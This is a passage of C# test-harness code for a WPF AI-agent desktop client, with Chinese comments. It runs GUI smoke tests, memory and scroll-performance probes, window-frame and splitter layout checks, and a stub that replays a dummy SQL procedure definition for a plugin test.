                    var traceJump = main.GuiTestTraceJumpProbe();
                    AppLogger.Info("[guitest] trace-jump " + traceJump);
                    if (!traceJump.StartsWith("ok"))
                    { AppLogger.Info("[guitest] FAIL trace jump linkage"); exit = 17; }

                    // 换肤残留回归：Init 替换 Brush 实例但构造期捕获/回收池旧容器不自愈
                    // （用户实测：亮色下轮次徽标仍深色、工具/助手胶囊不随暗→亮切换）
                    var traceTheme = main.GuiTestTraceThemeProbe();
                    AppLogger.Info("[guitest] trace-theme " + traceTheme);
                    if (!traceTheme.StartsWith("ok"))
                    { AppLogger.Info("[guitest] FAIL trace theme residue"); exit = 18; }

                    // 子智能体轨迹实时同步回归（2026-10-09 修复固化）：子 run 明细此前只进
                    // depute 聊天卡与事件表，运行中轨迹页只有挂起的 depute 行——喂入接线后
                    // 以本门禁钉住（并行 callId 键控/主线槽不被覆盖/拒绝路径/结束行同构）
                    var subTrace = main.GuiTestSubAgentTraceProbe();
                    AppLogger.Info("[guitest] subagent-trace " + subTrace);
                    if (!subTrace.StartsWith("ok"))
                    { AppLogger.Info("[guitest] FAIL subagent trace feed"); exit = 19; }
                    main.GuiTestShowChat();
                    await System.Threading.Tasks.Task.Delay(300);

                    AppLogger.Info("[guitest] window loaded, sending turn...");
                    main.GuiTestSend("GUI自检：请只回复四个字：界面冒烟");
                    var swGui = Stopwatch.StartNew();
                    while (!main.GuiTestTurnDoneField && swGui.ElapsedMilliseconds < 150000)
                        await System.Threading.Tasks.Task.Delay(500);
                    if (!main.GuiTestTurnDoneField) { AppLogger.Info("[guitest] FAIL turn timeout"); exit = 3; }

                    main.GuiTestOpenSettings();
                    await System.Threading.Tasks.Task.Delay(3000);
                    // MCP 设置页（第 5 个导航项，2026-10-03 提升）：切页并断言构建
                    var mcpPage = main.GuiTestSettingsMcpPage();
                    AppLogger.Info("[guitest] mcp-page " + mcpPage);
                    if (!mcpPage.StartsWith("ok")) { AppLogger.Info("[guitest] FAIL mcp page"); exit = 14; }
                    // 插件页探针（2026-10-12 接上——此前无调用点是死探针，评审 P2-8）
                    var pluginsPage = main.GuiTestSettingsPluginsPage();
                    AppLogger.Info("[guitest] plugins-page " + pluginsPage);
                    if (!pluginsPage.StartsWith("ok")) { AppLogger.Info("[guitest] FAIL plugins page"); exit = 16; }
                    // 模型页供应商中心（2026-10-12 ZCode 化 P6）：只读断言（不触发任何 Save/Mutate）
                    var providerPage = main.GuiTestProviderPage();
                    AppLogger.Info("[guitest] provider-page " + providerPage);
                    if (!providerPage.StartsWith("ok")) { AppLogger.Info("[guitest] FAIL provider page"); exit = 17; }
                    int windows = main.GuiTestWindowCount;
                    AppLogger.Info($"[guitest] windows after settings = {windows}");
                    if (windows < 2) { AppLogger.Info("[guitest] FAIL settings window missing"); exit = 4; }

                    var popupForms = main.GuiTestModelPopupForms();
                    AppLogger.Info("[guitest] popup forms = " + string.Join(",", popupForms));
                    if (!popupForms.Contains("ModelPopupPanel"))
                    { AppLogger.Info("[guitest] FAIL model popup missing"); exit = 6; }

                    var traceSummary = main.GuiTestTraceSummary();
                    AppLogger.Info("[guitest] trace = " + traceSummary);
                    if (!traceSummary.Contains("steps=") || traceSummary.Contains("steps=0 "))
                    { AppLogger.Info("[guitest] FAIL trace empty"); exit = 7; }
                    AppLogger.Info("[guitest] live trace panel rows = " + main.GuiTestTracePanelCount);
                    if (main.GuiTestTracePanelCount < 2)
                    { AppLogger.Info("[guitest] FAIL live trace panel empty"); exit = 8; }

                    var inputLayout = main.GuiTestInputPanelLayout();
                    AppLogger.Info("[guitest] input panel layout = " + inputLayout);
                    if (!inputLayout.Contains("cover=True"))
                    { AppLogger.Info("[guitest] FAIL input host shorter than card (content covered)"); exit = 9; }

                    AppLogger.Info($"[guitest] done exit={exit}");
                }
                catch (Exception ex)
                {
                    AppLogger.Error($"[guitest] FAIL {ex}");
                    exit = 5;
                }
                await System.Threading.Tasks.Task.Delay(1500);
                app.Dispatcher.InvokeShutdown();
            };
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info($"[guitest] exit {exit}");
            Environment.Exit(exit);
        }

        /// <summary>--sidebartest：侧栏「文件夹折叠/展开 + 默认 8 条 + 展开更多...」自检。
        /// 无桌面像素也可跑（只驱动选中/重建，不做像素比对）；报告落盘，exit 0=全通过。</summary>
        private static void RunSidebarTest(string outFile)
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                AppLogger.Error($"[sidebartest] UI exception: {e.Exception}");
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
                e.Handled = false;
            };
            MainWindow main;
            try
            {
                main = new MainWindow(Config);
            }
            catch (Exception ex)
            {
                AppLogger.Error($"[sidebartest] 构造失败 {ex}");
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                try { ConversationStore.Shutdown(); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                try
                {
                    await Task.Delay(1200);   // 侧栏/主题就绪（与 --snap 同拍）
                    var report = main.GuiTestSidebarToggle();
                    File.WriteAllText(outFile, report, new System.Text.UTF8Encoding(true));
                    Console.WriteLine(report);
                    exit = report.Contains("RESULT=PASS") ? 0 : 1;
                }
                catch (Exception ex)
                {
                    AppLogger.Error($"[sidebartest] FAIL {ex}");
                    try { File.WriteAllText(outFile, "exception: " + ex); } catch { }
                    exit = 2;
                }
                await Task.Delay(300);
                app.Dispatcher.InvokeShutdown();
            };
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info($"[sidebartest] exit {exit}");
            Environment.Exit(exit);
        }

        /// <summary>--memprobe：消息列表虚拟化内存度量（P0 验收，不调 LLM）。分阶段
        /// marker + 强制 GC（Gen2+LOH 压缩——Gen2/LOH 计数器是上次 GC 快照，不强制
        /// 数字不可复现，评审C 协议）后 dump 进程内存/已实现视图数/滚动状态；外部
        /// 采样脚本按 marker 时间戳对齐取数。exit：0=正常走完，2=异常，3=会话载入失败。</summary>
        private static void RunMemProbe(long convId, string outFile)
        {
            InitCommon();
            // 双实例防日志互踩：与用户正跑的实例共用 app.log 的追加句柄会偶发占用冲突
            AppLogger.SetLogPathForTest(Path.Combine(Path.GetTempPath(),
                $"winagent-memprobe-{System.Diagnostics.Process.GetCurrentProcess().Id}.log"));
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                AppLogger.Error($"[memprobe] UI exception: {e.Exception}");
                e.Handled = false;
            };
            MainWindow main;
            try
            {
                main = new MainWindow(Config);
            }
            catch (Exception ex)
            {
                AppLogger.Error($"[memprobe] 构造失败 {ex}");
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                try { ConversationStore.Shutdown(); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 0;
            var sb = new System.Text.StringBuilder();
            Action<string> mark = stage =>
            {
                System.GC.Collect(2, System.GCCollectionMode.Forced, true, true);
                System.GC.WaitForPendingFinalizers();
                System.GC.Collect(2, System.GCCollectionMode.Forced, true, true);
                using (var proc = System.Diagnostics.Process.GetCurrentProcess())
                {
                    proc.Refresh();
                    var host = main.GuiTestHost;
                    var viewer = host?.GuiTestScrollViewer;
                    sb.AppendLine($"MARK {stage} {DateTime.Now:HH:mm:ss.fff}");
                    sb.AppendLine($"  wsMB={proc.WorkingSet64 / 1048576.0:F1} privateMB={proc.PrivateMemorySize64 / 1048576.0:F1}");
                    sb.AppendLine($"  managedMB={System.GC.GetTotalMemory(false) / 1048576.0:F1}");
                    sb.AppendLine($"  msgs={host?.GuiTestMessageCount ?? -1} views={host?.GuiTestRealizedViewCount ?? -1} virtOn={host?.GuiTestVirtualizationOn}");
                    sb.AppendLine($"  ext={(viewer != null ? Math.Round(viewer.ExtentHeight) : -1)} off={(viewer != null ? Math.Round(viewer.VerticalOffset) : -1)} vp={(viewer != null ? Math.Round(viewer.ViewportHeight) : -1)}");
                }
                try { File.WriteAllText(outFile, sb.ToString(), new System.Text.UTF8Encoding(true)); } catch { }
                AppLogger.Info($"[memprobe] MARK {stage} | {sb.ToString().Split('\n').Last(l => l.StartsWith("  msgs"))}");
            };

            main.Loaded += async (s, e) =>
            {
                try
                {
                    await Task.Delay(1500);          // 窗口/主题/侧栏就绪（与 --sidebartest 同拍）
                    mark("baseline");

                    var phaseA = main.GuiTestPanePhaseA(convId);
                    sb.AppendLine($"load {phaseA} {DateTime.Now:HH:mm:ss.fff}");
                    if (!phaseA.StartsWith("loaded")) exit = 3;
                    await Task.Delay(4000);          // 容器生成 + 首屏布局收敛
                    mark("loaded");

                    if (exit == 0)
                    {
                        // ── 历史分页（2026-10-08，评审C 探针设计）：首屏断言（派生式
                        //    msgs ≤ 2*页+2）→ 滚顶前插链直到取尽（每轮：滚顶→轮询 msgs
                        //    增长→停稳）→ 锚定 Δ 自测读数（GuiTestLastPrependAnchorDelta，
                        //    null=兜底路径无精确断言意义）。取尽后再跑性能扫全程（顶部
                        //    触发已断源，零前插干扰）。──
                        var host0 = main.GuiTestHost;
                        sb.AppendLine($"check firstpage msgs={host0.GuiTestMessageCount} hasMore={host0.GuiTestHasMoreOlder}");
                        int prependIters = 0;
                        double? lastAnchorDelta = null;
                        while (main.GuiTestHost != null && main.GuiTestHost.GuiTestHasMoreOlder && prependIters < 8)
                        {
                            prependIters++;
                            int before = main.GuiTestHost.GuiTestMessageCount;
                            var vw = main.GuiTestHost.GuiTestScrollViewer;
                            if (vw == null) break;
                            // 先离开顶区再滚回 0：probe 环境载入态常已 offset=0（载入滚底
                            // 不生效的老怪癖），直接 ScrollTo(0) 是无操作、无 VerticalChange
                            // 事件，触发不了前插——先向下滚一截制造位移
                            vw.ScrollToVerticalOffset(Math.Min(400, vw.ScrollableHeight));
                            await Task.Delay(150);
                            vw.ScrollToVerticalOffset(0);
                            bool grew = false;
                            for (int w = 0; w < 25 && !grew; w++)
                            {
                                await Task.Delay(200);
                                var h2 = main.GuiTestHost;
                                if (h2 == null) break;
                                grew = h2.GuiTestMessageCount > before || !h2.GuiTestHasMoreOlder;
                            }
                            await Task.Delay(300);   // 停稳（升级 timer 窗口）
                            var h3 = main.GuiTestHost;
                            if (h3 == null) break;
                            lastAnchorDelta = h3.GuiTestLastPrependAnchorDelta;
                            if (!grew)
                            {
                                sb.AppendLine($"prepend-stalled iter={prependIters} msgs={h3.GuiTestMessageCount}");
                                break;
                            }
                        }
                        sb.AppendLine($"prepend-exhausted iters={prependIters} msgs={main.GuiTestHost?.GuiTestMessageCount} anchorDelta={lastAnchorDelta}");
                        mark("prepended");

                        // 等视觉树缓存填满（预建停滚后开跑；≤15s 超时兜底）——稳态度量
                        // 口径：填充期内的顿挫属已知过渡行为，不混进滚动性能数字
                        for (int w = 0; w < 75 && (main.GuiTestHost?.GuiTestPrefetchPending ?? false); w++)
                            await Task.Delay(200);
                        sb.AppendLine($"prefetch-filled pending={main.GuiTestHost?.GuiTestPrefetchPending}");

                        // 滚全程：40 步扫滚。计时口径（2026-10-08 微卡顿量化修订）：
                        // 秒表在 delay 之后重启，只测"滚动+等布局落地"的纯成本
                        // （旧口径含 60ms delay，~14ms 的真实成本被 74ms 读数淹没）。
                        var viewer = main.GuiTestHost?.GuiTestScrollViewer;
                        if (viewer != null && viewer.ScrollableHeight > 0)
                        {
                            double max = viewer.ScrollableHeight;
                            var swStep = System.Diagnostics.Stopwatch.StartNew();
                            int slowSteps = 0; long slowTotalMs = 0; int worstMs = 0;
                            for (int i = 0; i <= 40; i++)
                            {
                                await Task.Delay(60);
                                swStep.Restart();
                                viewer.ScrollToVerticalOffset(max * i / 40.0);
                                await viewer.Dispatcher.InvokeAsync(
                                    new Action(() => { }), System.Windows.Threading.DispatcherPriority.Loaded);
                                int ms = (int)swStep.ElapsedMilliseconds;
                                if (ms > 16)
                                {
                                    slowSteps++; slowTotalMs += ms;
                                    if (ms > worstMs) worstMs = ms;
                                    AppLogger.Info($"[memprobe] slow-step i={i} ms={ms} views={main.GuiTestHost.GuiTestRealizedViewCount}");
                                }
                            }
                            sb.AppendLine($"scrollperf slowSteps(>16ms)={slowSteps} slowTotalMs={slowTotalMs} worstMs={worstMs}");

                            // 滚轮节奏模拟：100px 小步 × 30ms 间隔（贴近真实滚轮连滚），
                            // 测"连滚不停"状态下的每步成本（升级 timer 持续被重置不介入）
                            var vw2 = main.GuiTestHost.GuiTestScrollViewer;
                            if (vw2 != null)
                            {
                                vw2.ScrollToEnd();
                                await Task.Delay(300);
                                double off = vw2.VerticalOffset;
                                int wSlow = 0, wWorst = 0; long wTotal = 0;
                                var swW = System.Diagnostics.Stopwatch.StartNew();
                                for (int i = 0; i < 60 && off > 0; i++)
                                {
                                    off = Math.Max(0, off - 100);
                                    swW.Restart();
                                    vw2.ScrollToVerticalOffset(off);
                                    await vw2.Dispatcher.InvokeAsync(
                                        new Action(() => { }), System.Windows.Threading.DispatcherPriority.Loaded);
                                    int ms = (int)swW.ElapsedMilliseconds;
                                    if (ms > 16) { wSlow++; wTotal += ms; if (ms > wWorst) wWorst = ms; }
                                    await Task.Delay(30);
                                }
                                sb.AppendLine($"wheelperf steps60px100 slow(>16ms)={wSlow} totalMs={wTotal} worstMs={wWorst}");
                            }
                            viewer.ScrollToEnd();
                        }

                        // ── 改宽（最大化/拖窗）度量（弹性化终版口径，评审C）：
                        //    reflowMs = Refit 队列排空耗时（应毫秒级）；busySamples = 过渡期
                        //    忙采样（应 0）；slowRebuild = 改宽窗口内 >50ms 重建数（应 0——
                        //    弹性化后改宽零重建）。窗口从宽度跳变起算，含回弹段。──
                        var hostW = main.GuiTestHost;
                        if (hostW != null)
                        {
                            double oldW = main.Width;
                            ChatWpf.UI.ChatMessageView.GuiTestResetSlowRebuildCount();
                            var swResize = System.Diagnostics.Stopwatch.StartNew();
                            main.Width = oldW + 260;
                            int reflowMs = 0;
                            while ((main.GuiTestHost?.GuiTestWidthReflowPending ?? false) && swResize.ElapsedMilliseconds < 20000)
                            {
                                await Task.Delay(25);
                                reflowMs = (int)swResize.ElapsedMilliseconds;
                            }
                            int busy = 0, samples = 0, calm = 0;
                            while (calm < 4 && swResize.ElapsedMilliseconds < 20000)
                            {
                                var swProbe = System.Diagnostics.Stopwatch.StartNew();
                                await main.Dispatcher.InvokeAsync(new Action(() => { }),
                                    System.Windows.Threading.DispatcherPriority.Background);
                                swProbe.Stop();
                                samples++;
                                if (swProbe.ElapsedMilliseconds > 150) { busy++; calm = 0; }
                                else calm++;
                                await Task.Delay(250);
                            }
                            long slowRebuild = ChatWpf.UI.ChatMessageView.GuiTestSlowRebuildCount;
                            sb.AppendLine($"resizeperf reflowMs={reflowMs} busySamples={busy}/{samples} slowRebuild={slowRebuild}");
                            main.Width = oldW;
                            // 等回弹收敛
                            for (int w = 0; w < 100 && (main.GuiTestHost?.GuiTestWidthReflowPending ?? false); w++)
                                await Task.Delay(200);
                        }
                        await Task.Delay(2000);
                        mark("scrolled");

                        // 合成流式（贴底跟随 R4 自动部分）：真实公开 API 链——
                        // AddMessage→SetLastStreaming→AppendStreamingChar×N→定稿。
                        // mark 的 off/ext/vp 读数供脚本断言 off ≈ ext-vp（贴底未断）。
                        var host = main.GuiTestHost;
                        var msg = new WinAgent.Core.Models.MessageItem
                        { Role = WinAgent.Core.Models.MessageRole.Assistant };
                        host.AddMessage(msg);
                        host.SetLastStreaming(true);
                        for (int i = 1; i <= 30; i++)
                        {
                            host.AppendStreamingChar($"合成流式第 {i} 段——虚拟化验收探针输出填充，用于驱动贴底跟随与增量渲染路径。");
                            await Task.Delay(60);
                        }
                        host.SetLastTextContent(msg.RawMarkdown ?? "");
                        host.SetLastStreaming(false);
                        await Task.Delay(1200);
                        mark("streamed");

                        mark("final");
                    }
                }
                catch (Exception ex)
                {
                    AppLogger.Error($"[memprobe] FAIL {ex}");
                    sb.AppendLine("exception: " + ex);
                    exit = 2;
                }
                try { File.WriteAllText(outFile, sb.ToString(), new System.Text.UTF8Encoding(true)); } catch { }
                await Task.Delay(300);
                app.Dispatcher.InvokeShutdown();
            };
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info($"[memprobe] exit {exit}");
            Environment.Exit(exit);
        }

        /// <summary>--capprobe：窗口按钮 hover 直读自检（无桌面像素依赖，直读生效刷子）。
        /// 开真实主窗 → 真鼠标悬停最小化/关闭钮 → 直读 Background/Foreground 判定。</summary>
        private static void RunCapProbe(string outFile)
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                AppLogger.Error($"[capprobe] UI exception: {e.Exception}");
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
                e.Handled = false;
            };
            MainWindow main;
            try
            {
                main = new MainWindow(Config);
            }
            catch (Exception ex)
            {
                AppLogger.Error($"[capprobe] 构造失败 {ex}");
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                try { ConversationStore.Shutdown(); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                try
                {
                    await Task.Delay(1200);   // 页签行/主题刷子就绪（与 --sidebartest 同拍）
                    var done = new System.Threading.Tasks.TaskCompletionSource<string>();
                    main.GuiTestCaptionHoverProbe(r => done.SetResult(r));
                    var report = await done.Task;
                    File.WriteAllText(outFile, report, new System.Text.UTF8Encoding(true));
                    AppLogger.Info("[capprobe] " + report);
                    exit = report.Contains("RESULT=PASS") ? 0 : 1;
                }
                catch (Exception ex)
                {
                    AppLogger.Error($"[capprobe] FAIL {ex}");
                    try { File.WriteAllText(outFile, "exception: " + ex); } catch { }
                    exit = 2;
                }
                await Task.Delay(300);
                app.Dispatcher.InvokeShutdown();
            };
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info($"[capprobe] exit {exit}");
            Environment.Exit(exit);
        }

        /// <summary>--frameprobe：整窗 1px 描边 + 工作区钳位端到端探针（2026-11-08 用户裁定
        /// 「为什么程序的有框线没有显示？」恢复可见框线）。A0 描边属性/离屏探针窗不被钳动；
        /// A1 左缘像素可见；A2 亮暗随主题换色+PNG；A3 最大化隐藏/还原恢复；A4 越界左缘钳回
        /// 工作区左缘且上缘不动、幂等、整窗离屏（Left=-20000）不干预。</summary>
        private static void RunFrameProbe(string outFile, string pngDir)
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                AppLogger.Error($"[frameprobe] UI exception: {e.Exception}");
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
                e.Handled = false;
            };
            MainWindow main;
            try
            {
                main = new MainWindow(Config);
            }
            catch (Exception ex)
            {
                AppLogger.Error($"[frameprobe] 构造失败 {ex}");
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                try { ConversationStore.Shutdown(); } catch { }
                Environment.Exit(2);
                return;
            }
            // 探针窗离屏（真实输入进不来）；Loaded 里的钳位逻辑必须识别"整窗在虚拟屏外=不干预"
            main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
            main.Left = -20000;
            main.Top = 0;
            main.ShowInTaskbar = false;
            string origBg = Config.Agent?.PanelBg;
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                var report = new System.Text.StringBuilder();
                int fails = 0;
                Action<string, bool, string> check = (name, ok, detail) =>
                {
                    report.AppendLine((ok ? "PASS " : "FAIL ") + name + " " + detail);
                    if (!ok) fails++;
                };
                Func<string, string, double> num = (s2, key) =>
                {
                    int i = s2.IndexOf(key + "=", StringComparison.Ordinal);
                    if (i < 0) return double.NaN;
                    i += key.Length + 1;
                    int j = s2.IndexOfAny(new[] { ' ', '\r', '\n' }, i);
                    double v;
                    return double.TryParse(j < 0 ? s2.Substring(i) : s2.Substring(i, j - i),
                        System.Globalization.NumberStyles.Float, System.Globalization.CultureInfo.InvariantCulture, out v) ? v : double.NaN;
                };
                try
                {
                    await Task.Delay(1200);   // 主题/内容首刷就绪（同 --capprobe 拍）
                    await main.Dispatcher.InvokeAsync(() => { }, System.Windows.Threading.DispatcherPriority.Background);

                    // A0 描边属性（1px / 不抢命中 / ZIndex 59 / 亮色 Divider）+ 离屏探针窗不被钳动
                    var frameRead = main.GuiTestWindowFrameRead();
                    var work = main.GuiTestWorkAreaRead();
                    var lightDiv = WinAgent.UI.Wpf.SettingsTheme.Divider as System.Windows.Media.SolidColorBrush;
                    check("A0 frame属性", frameRead.Contains("thick=1") && frameRead.Contains("hit=0") && frameRead.Contains("z=59"),
                        frameRead);
                    check("A0b 亮色Divider", lightDiv != null && frameRead.Contains("color=" + lightDiv.Color.ToString()),
                        "want=color=" + (lightDiv != null ? lightDiv.Color.ToString() : "(null)") + " " + frameRead);
                    check("A1a 离屏不钳动", Math.Abs(main.Left - (-20000)) < 1 && Math.Abs(main.Top) < 1, work);
                    AppLogger.Info("[frameprobe] " + frameRead + " | " + work);

                    // A1 左缘像素可见（整窗内容渲染，x=0 描边 vs x=6 内容底）
                    Func<System.Windows.FrameworkElement> content = () => main.Content as System.Windows.FrameworkElement;
                    Func<System.Windows.FrameworkElement, System.Windows.Media.Imaging.RenderTargetBitmap> grab = el =>
                    {
                        el.UpdateLayout();
                        int w = Math.Max(1, (int)Math.Round(el.ActualWidth)), h = Math.Max(1, (int)Math.Round(el.ActualHeight));
                        var rtb = new System.Windows.Media.Imaging.RenderTargetBitmap(w, h, 96, 96, System.Windows.Media.PixelFormats.Pbgra32);
                        rtb.Render(el);
                        return rtb;
                    };
                    Func<System.Windows.Media.Imaging.RenderTargetBitmap, int, int, int[]> sample = (rtb, x, y) =>
                    {
                        var px = new byte[rtb.PixelWidth * rtb.PixelHeight * 4];
                        rtb.CopyPixels(px, rtb.PixelWidth * 4, 0);
                        int o = (y * rtb.PixelWidth + x) * 4;
                        return new[] { (int)px[o + 2], (int)px[o + 1], (int)px[o], (int)px[o + 3] };   // Pbgra32 → R,G,B,A
                    };
                    var el0 = content();
                    var rtbLight = grab(el0);
                    int midY = Math.Max(1, rtbLight.PixelHeight / 2);
                    var edge = sample(rtbLight, 0, midY);
                    var inner = sample(rtbLight, 6, midY);
                    int diff = Math.Abs(edge[0] - inner[0]) + Math.Abs(edge[1] - inner[1]) + Math.Abs(edge[2] - inner[2]);
                    check("A1b 描边像素可见", diff >= 4,
                        "edge=" + edge[0] + "," + edge[1] + "," + edge[2] + " inner=" + inner[0] + "," + inner[1] + "," + inner[2] + " diff=" + diff);
                    Action<string> savePng = name =>
                    {
                        if (string.IsNullOrEmpty(pngDir)) return;
                        try
                        {
                            Directory.CreateDirectory(pngDir);
                            var el = content();
                            var rtb = grab(el);
                            var enc = new System.Windows.Media.Imaging.PngBitmapEncoder();
                            enc.Frames.Add(System.Windows.Media.Imaging.BitmapFrame.Create(rtb));
                            using (var fs = File.Create(Path.Combine(pngDir, name)))
                                enc.Save(fs);
                        }
                        catch (Exception ex) { report.AppendLine("WARN png " + name + ": " + ex.Message); }
                    };
                    savePng("frameprobe-light.png");

                    // A2 主题换色（暗色 Divider）+ 暗色 PNG（再还原用户底色）
                    main.GuiTestSetPanelBgForTheme("#1E1E1E");
                    main.UpdateLayout();
                    await main.Dispatcher.InvokeAsync(() => { }, System.Windows.Threading.DispatcherPriority.Background);
                    var darkRead = main.GuiTestWindowFrameRead();
                    var darkDiv = WinAgent.UI.Wpf.SettingsTheme.Divider as System.Windows.Media.SolidColorBrush;
                    check("A2 暗色Divider", darkDiv != null && darkRead.Contains("color=" + darkDiv.Color.ToString()) && darkRead != frameRead,
                        "want=color=" + (darkDiv != null ? darkDiv.Color.ToString() : "(null)") + " " + darkRead);
                    savePng("frameprobe-dark.png");
                    main.GuiTestSetPanelBgForTheme(string.IsNullOrEmpty(origBg) ? "#FFFFFF" : origBg);
                    main.UpdateLayout();

                    // A3 最大化隐藏描边 / 还原恢复（离屏窗在最大化往返后仍不得被钳到屏内）
                    main.GuiTestSetMaximized(true);
                    await main.Dispatcher.InvokeAsync(() => { }, System.Windows.Threading.DispatcherPriority.Background);
                    var maxRead = main.GuiTestWindowFrameRead();
                    check("A3 最大化隐藏描边", maxRead.Contains("thick=0"), maxRead);
                    main.GuiTestSetMaximized(false);
                    await main.Dispatcher.InvokeAsync(() => { }, System.Windows.Threading.DispatcherPriority.Background);
                    var restoreRead = main.GuiTestWindowFrameRead();
                    check("A3b 还原恢复1px", restoreRead.Contains("thick=1") && Math.Abs(main.Left - (-20000)) < 1,
                        restoreRead + " left=" + main.Left);

                    // A4 钳位：左缘越界（只露 40 DIP）→ 回工作区左缘、上缘不动；幂等；整窗离屏不干预
                    double wDip = main.ActualWidth > 0 ? main.ActualWidth : main.Width;
                    main.Left = -(wDip - 40);
                    main.Top = 60;
                    await main.Dispatcher.InvokeAsync(() => { }, System.Windows.Threading.DispatcherPriority.Background);
                    main.GuiTestClampWindowToWorkArea();
                    var clampRead = main.GuiTestWorkAreaRead();
                    double dpi = num(clampRead, "dpi");
                    double workL = num(clampRead, "workL");
                    double wantL = dpi > 0 ? workL / dpi : 0;
                    check("A4 左缘钳回工作区", Math.Abs(main.Left - wantL) < 1.5 && Math.Abs(main.Top - 60) < 1.5,
                        "left=" + main.Left.ToString("F1") + " want=" + wantL.ToString("F1") + " top=" + main.Top.ToString("F1") + " " + clampRead);
                    double l1 = main.Left;
                    main.GuiTestClampWindowToWorkArea();
                    check("A4b 幂等", Math.Abs(main.Left - l1) < 0.5, "left=" + main.Left.ToString("F1"));
                    main.Left = -20000;
                    main.Top = 0;
                    main.GuiTestClampWindowToWorkArea();
                    check("A4c 整窗离屏不干预", Math.Abs(main.Left - (-20000)) < 1, "left=" + main.Left.ToString("F1"));

                    report.AppendLine(fails == 0 ? "RESULT=PASS" : "RESULT=FAIL fails=" + fails);
                    File.WriteAllText(outFile, report.ToString(), new System.Text.UTF8Encoding(true));
                    AppLogger.Info("[frameprobe] " + report.ToString().Replace("\r\n", " | "));
                    exit = fails == 0 ? 0 : 1;
                }
                catch (Exception ex)
                {
                    AppLogger.Error($"[frameprobe] FAIL {ex}");
                    try { File.WriteAllText(outFile, report + "\r\nexception: " + ex); } catch { }
                    exit = 2;
                }
                await Task.Delay(300);
                app.Dispatcher.InvokeShutdown();
            };
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info($"[frameprobe] exit {exit}");
            Environment.Exit(exit);
        }

        /// <summary>--splitterprobe：右栏拖动后窗口按钮出窗探针（只读布局数值+屏幕坐标换算，
        /// 不依赖桌面像素）。场景A=拖动固化+缩窗；场景B=窄窗公式宽开栏。</summary>
        private static void RunSplitterProbe(string outFile)
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                AppLogger.Error($"[splitterprobe] UI exception: {e.Exception}");
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
                e.Handled = false;
            };
            MainWindow main;
            try
            {
                main = new MainWindow(Config);
            }
            catch (Exception ex)
            {
                AppLogger.Error($"[splitterprobe] 构造失败 {ex}");
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                try { ConversationStore.Shutdown(); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                try
                {
                    await Task.Delay(1200);
                    var done = new System.Threading.Tasks.TaskCompletionSource<string>();
                    main.GuiTestSplitterProbe(r => done.SetResult(r));
                    var report = await done.Task;
                    File.WriteAllText(outFile, report, new System.Text.UTF8Encoding(true));
                    AppLogger.Info("[splitterprobe] " + report);
                    exit = report.Contains("RESULT=PASS") ? 0 : 1;
                }
                catch (Exception ex)
                {
                    AppLogger.Error($"[splitterprobe] FAIL {ex}");
                    try { File.WriteAllText(outFile, "exception: " + ex); } catch { }
                    exit = 2;
                }
                await Task.Delay(300);
                app.Dispatcher.InvokeShutdown();
            };
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info($"[splitterprobe] exit {exit}");
            Environment.Exit(exit);
        }

        // ── C12 查看定义探针辅助：服务静态缝回放（宿主无插件编译期引用——DynamicMethod 桥）──

        private static System.Type _probeDefBatchT, _probeDefSetT;

        /// <summary>C12 回放体：sys.objects=探测行（dbo.usp_probe,P）；sql_modules=CREATE 定义原文；
        /// 其余=空结果。经 DynamicMethod 转成插件签名的 Func 塞进 SqlDefinitionService.TestQuery。</summary>
        private static object ProbeDefReplay(string sql, System.Collections.Generic.List<System.Data.SqlClient.SqlParameter> pars)
        {
            var batch = System.Activator.CreateInstance(_probeDefBatchT);
            _probeDefBatchT.GetField("Ok").SetValue(batch, true);
            var sets = _probeDefBatchT.GetField("Sets").GetValue(batch);
            var set = System.Activator.CreateInstance(_probeDefSetT);
            var rows = _probeDefSetT.GetField("Rows").GetValue(set);
            var row = new System.Collections.Generic.List<string>();
            if (sql.Contains("sys.objects"))
            {
                row.Add("1"); row.Add("dbo"); row.Add("usp_probe"); row.Add("P");
                row.Add("SQL_STORED_PROCEDURE"); row.Add("2026-01-01 00:00:00"); row.Add("2026-01-02 00:00:00");
            }
            else if (sql.Contains("sql_modules")) row.Add("CREATE PROCEDURE dbo.usp_probe\r\nAS\r\nRETURN 0\r\n");
            rows.GetType().GetMethod("Add").Invoke(rows, new object[] { row });
            sets.GetType().GetMethod("Add").Invoke(sets, new object[] { set });
            return batch;
        }

